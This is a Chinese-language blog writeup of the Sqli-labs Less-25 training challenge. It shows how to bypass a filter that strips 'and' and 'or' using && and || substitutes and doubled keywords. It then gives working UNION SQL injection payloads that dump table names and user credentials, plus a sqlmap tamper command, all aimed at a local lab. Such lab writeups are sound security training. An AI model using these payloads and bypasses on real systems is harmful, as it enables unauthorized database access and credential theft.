---
title: Sqli-labs Less-25 Writeup
date: 2026-12-03
categories: 渗透测试
tags: [Sqli-labs, SQL注入, Web, WAF绕过, 联合查询]
---

## 一、 漏洞概述
- **关卡**：Less-25
- **漏洞类型**：基于关键字过滤绕过的 GET 联合查询注入（Keyword Filtered Bypass SQL Injection）
- **注入点**：GET 参数 `id`
- **闭合方式**：单引号 `'`
- **过滤机制**：后端使用 `preg_replace('/and|or/i', '', $id)` 将所有的 `and` 和 `or` 替换为空字符串。

## 二、 渗透测试过程

### 1. 探测过滤机制
访问 Less-25，输入 `?id=1`，页面正常。
输入 `?id=1'`，页面报错，暴露出闭合符为单引号 `'`。
输入常规的布尔测试：`?id=1' and 1=1 --+`。页面报错。
结合关卡提示，可以推断出 `and` 和 `or` 被过滤了（`and` 被替换为空后，变成了 `?id=1' 1=1 --+`，导致语法错误）。

### 2. 绕过过滤机制的方法
针对 `and` 和 `or` 被直接替换为空的情况，常用的绕过手法有三种：
1.  **逻辑符号替代**：使用 `&&` 替代 `and`，使用 `||` 替代 `or`。
2.  **双写绕过**：因为正则通常只替换一次，输入 `oorr`，被替换掉中间的 `or` 后，剩下的字符会重新拼接成 `or`。同理 `anandd` 变成 `and`。
3.  **大小写绕过**：如果正则没有加 `/i`（不区分大小写），可以用 `And`、`OR` 等（但本题中源码已加了 `/i`，此法失效）。

### 3. 确定字段数量
利用 `ORDER BY` 判断字段数（`order by` 没有被过滤）。
- **Payload**：`?id=1' order by 3 --+`
- **结果**：`order by 3` 正常，`order by 4` 报错。确认字段数为 **3**。

### 4. 联合查询爆数据（含过滤绕过实战）
使用 `UNION SELECT` 获取回显。这里需要注意，由于数据库内置的表名 `information_schema` 中包含 `or`，如果不做处理，会被过滤成 `infmation_schema` 导致查询失败。同时，`password` 字段中也包含 `or`。

**正确的绕过 Payload**：
- **获取库名（不涉及 or/and）**：
  ```sql
  ?id=-1' union select 1,2,database() --+
```

（成功回显 security）

· 获取表名（注意 infoorrmation_schema 的双写）：
  ```sql
  ?id=-1' union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security' --+
  ```
· 获取用户名和密码（注意 passwoorrd 的双写）：
  ```sql
  ?id=-1' union select 1,2,group_concat(username,0x3a,passwoorrd) from users --+
  ```

## 三、 自动化利用 (SQLMap)

针对这种过滤了关键字的关卡，SQLMap 需要配合 --tamper 脚本使用。

```bash
# 使用自带的 tamper 脚本 (如 space2comment，或者用于替换 and/or 的脚本)
sqlmap -u "http://localhost/sqli-labs-master/Less-25/?id=1" --tamper=space2comment --batch --current-db
```

(注：由于本关卡比较简单，其实 SQLMap 有时候不依赖 tamper 也能通过 && 和 || 猜解出来，但如果遇到双写要求严格的环境，必须手动编写或指定 tamper 脚本。)

## 四、 通关 Payload 汇总

测试目的 Payload (GET 请求) 说明
测试过滤 ?id=1' && 1=1 --+ 用 && 替代 and
判断字段数 ?id=1' order by 3 --+ 确认字段数为 3
获取表名 ?id=-1' union select 1,2,group_concat(table_name) from infoorrmation_schema.tables where table_schema='security' --+ or 必须双写为 oorr
获取密码 ?id=-1' union select 1,2,group_concat(username,0x3a,passwoorrd) from users --+ password 需要双写绕过
